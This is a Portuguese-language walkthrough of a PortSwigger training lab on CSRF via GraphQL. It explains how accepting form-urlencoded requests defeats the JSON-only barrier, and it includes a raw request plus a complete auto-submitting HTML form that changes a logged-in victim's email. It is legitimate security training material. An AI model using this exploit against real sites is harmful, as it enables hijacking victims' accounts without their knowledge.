# Lab 05 — Performing CSRF via GraphQL

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/graphql/lab-graphql-csrf-via-graphql-api  
**Categoria:** GraphQL

## Objetivo
Forçar um usuário autenticado a realizar uma mutation GraphQL via CSRF, alterando seu endereço de email sem sua intenção.

## Vulnerabilidade
O endpoint GraphQL aceita requisições com `Content-Type: application/x-www-form-urlencoded` além do `application/json` padrão. Formulários HTML só podem enviar requisições com content-types simples (form-urlencoded, multipart/form-data, text/plain) — não conseguem enviar `application/json`. Como o servidor aceita form-urlencoded, um formulário HTML malicioso pode disparar mutations GraphQL, configurando uma vulnerabilidade CSRF clássica.

## Passos para resolver
1. Acesse a funcionalidade de mudança de email. Observe que usa mutation GraphQL via POST com `Content-Type: application/json`.
2. No Repeater, mude o `Content-Type` para `application/x-www-form-urlencoded` e envie:
   ```
   query=mutation{changeEmail(input:{email:"csrf@attack.com"}){email}}
   ```
3. Se o servidor aceitar (resposta 200), é vulnerável a CSRF.
4. Crie o exploit CSRF na página do exploit server.
5. Entregue o link à vítima. O email é alterado sem sua intenção.

## Payload / Script

**Teste de content-type no Repeater:**
```
POST /graphql/v1 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

query=mutation{changeEmail(input:{email:"csrf@attack.com"}){email}}
```

**Exploit HTML (hospede no exploit server):**
```html
<html>
  <body>
    <form id="csrf-form" method="POST" action="https://SEU-LAB-ID.web-security-academy.net/graphql/v1">
      <input type="hidden" name="query" value="mutation changeEmail($input: ChangeEmailInput!) { changeEmail(input: $input) { email } }">
      <input type="hidden" name="variables" value='{"input":{"email":"hacker@evil.com"}}'>
    </form>
    <script>document.getElementById('csrf-form').submit();</script>
  </body>
</html>
```

## Por que funciona
Navegadores implementam a política de Same-Origin para requisições AJAX, mas permitem que formulários HTML façam requisições cross-origin com content-types simples. A proteção CSRF do servidor depende do fato de que apenas `application/json` (não enviável por formulários) é aceito. Ao aceitar `application/x-www-form-urlencoded`, o servidor remove essa barreira. Um formulário HTML pode então enviar a query GraphQL como parâmetro de form. Como o navegador da vítima inclui automaticamente os cookies de sessão na requisição cross-origin (formulário), a mutation é executada no contexto autenticado da vítima.
